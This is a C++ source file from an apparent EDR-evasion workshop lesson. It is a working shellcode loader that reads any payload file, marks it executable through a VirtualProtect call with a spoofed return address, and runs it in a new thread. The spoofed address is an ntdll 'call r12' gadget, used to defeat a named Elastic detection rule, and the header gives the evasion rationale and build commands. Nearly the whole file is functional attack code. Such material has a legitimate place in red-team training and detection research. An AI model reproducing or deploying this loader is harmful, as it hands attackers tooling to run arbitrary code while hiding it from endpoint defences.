// ===========================================================================
// 3.1  Stack Spoofing — hide the unbacked caller of VirtualProtect
//      EDR Evasion Techniques Workshop — Part 3 (Loader: Stack Spoofing), 3.1
//      Educational / authorized lab use only.
//
// Elastic rules inspect the call stack of monitored APIs, e.g.
//   memory_protection_change_via_virtualprotect: VirtualProtect with
//   behaviors == "allocate_shellcode", RW -> R-X, target "Unbacked".
// The give-away is the RETURN ADDRESS on the stack: a normal call from our
// loader leaves an address inside the unbacked payload buffer on the stack.
//
// Patch() (asm/spoof.asm) fixes that without a single "call" instruction:
//   * the arguments are marshalled manually; the target API is reached with a
//     JMP (a call would push the unbacked address — PDF 3.1.2)
//   * [rsp] holds a FAKE return address: a "call r12" gadget (41 FF D4)
//     inside ntdll — the API's stack now shows ntdll as the caller
//     (ntdll!qsort on the author's build, PDF 3.1.5)
//   * when the API returns into the gadget, "call r12" jumps to the Fixup
//     label (r12), restoring registers and the stack frame
//
// This loader is still the Part-1 style VirtualAlloc runner — ONLY the
// VirtualProtect call is spoofed, so the shellcode itself still starts from
// unbacked memory (PDF 3.3.1 calls out exactly this intermediate state).
//
// BUILD:  x64 Native Tools Command Prompt for VS 2022
//         ml64 /c asm\spoof.asm
//         cl /EHsc /W4 3_1_stack_spoofing.cpp spoof.obj /Fe:3_1_stack_spoofing.exe
// RUN:    3_1_stack_spoofing.exe [calc.bin]
// DEBUG (PDF 3.1.4): uncomment __debugbreak(); then run debug.bat
//         (WinDbg: bu KERNELBASE!VirtualProtect) and compare the stack trace
//         of VirtualProtect before/after spoofing.
// ELASTIC (PDF 3.1.5): the Unbacked rule no longer fires, but the ROP gadget
//   rule may (it inspects the trailing bytes at the return destination) —
//   3.2 addresses the remaining stack quality issues.
// ===========================================================================

#include "common.h"

int main(int argc, char* argv[]) {
    const char* pszPayloadPath = (argc > 1) ? argv[1] : "calc.bin";

    std::vector<BYTE> payload;
    if (!ReadPayload(pszPayloadPath, payload)) {
        return 1;
    }

    // ---- Step 0: find the gadgets in ntdll .text ----
    SPOOF_CONTEXT ctx = {};
    if (!FindGadgets(&ctx) || !ctx.bReady) {
        return 1;
    }

    // ---- Step 1: allocate RW workspace (unbacked — still the Part-1 way) ----
    LPVOID execMem = VirtualAlloc(nullptr, payload.size(),
                                  MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!execMem) {
        std::cerr << "[-] VirtualAlloc failed: " << GetLastError() << "\n";
        return 1;
    }

    // ---- Step 2: copy payload ----
    memcpy(execMem, payload.data(), payload.size());
    std::cout << "[+] Payload copied to 0x" << std::hex
              << reinterpret_cast<UINT_PTR>(execMem) << std::dec << "\n";

    // __debugbreak();  // <- uncomment for WinDbg debugging (3.1.4 / debug.bat)

    // ---- Step 3: RW -> RX through the spoofed call ----
    // Patch(target, nArgs, gadget, arg1..argN): VirtualProtect takes 4
    // arguments, so everything travels in registers and uArgCount = 4.
    DWORD dwOldProtection = 0;
    std::cout << "[+] Calling VirtualProtect via Patch (spoofed return address)\n";
    UINT_PTR uResult = Patch(reinterpret_cast<PVOID>(VirtualProtect), 4,
                             ctx.pGadget,
                             execMem,                                                 // lpAddress
                             reinterpret_cast<PVOID>(static_cast<UINT_PTR>(payload.size())),  // dwSize
                             reinterpret_cast<PVOID>(static_cast<UINT_PTR>(PAGE_EXECUTE_READ)), // flNewProtect
                             reinterpret_cast<PVOID>(&dwOldProtection));              // lpflOldProtect
    if (uResult == 0) {
        std::cerr << "[-] VirtualProtect (spoofed) failed: " << GetLastError() << "\n";
        return 1;
    }
    std::cout << "[+] VirtualProtect OK (old protection 0x" << std::hex
              << dwOldProtection << std::dec << ")\n";
    std::cout << "[i] In WinDbg, the VirtualProtect call stack now shows the "
              << "ntdll gadget as the caller instead of Unbacked\n";

    // ---- Step 4: execute (still unbacked — 3.3 fixes the origin) ----
    DWORD dwThreadId = 0;  // out-parameter: always pass a real address
    HANDLE hThread = CreateThread(nullptr, 0,
        reinterpret_cast<LPTHREAD_START_ROUTINE>(execMem), nullptr, 0, &dwThreadId);
    if (!hThread) {
        std::cerr << "[-] CreateThread failed: " << GetLastError() << "\n";
        return 1;
    }
    std::cout << "[+] Thread " << dwThreadId << " started (execution from unbacked "
              << "memory is expected here — 3.3 fixes that)\n";

    WaitForSingleObject(hThread, INFINITE);
    CloseHandle(hThread);

    std::cout << "[+] Done\n";
    return 0;
}
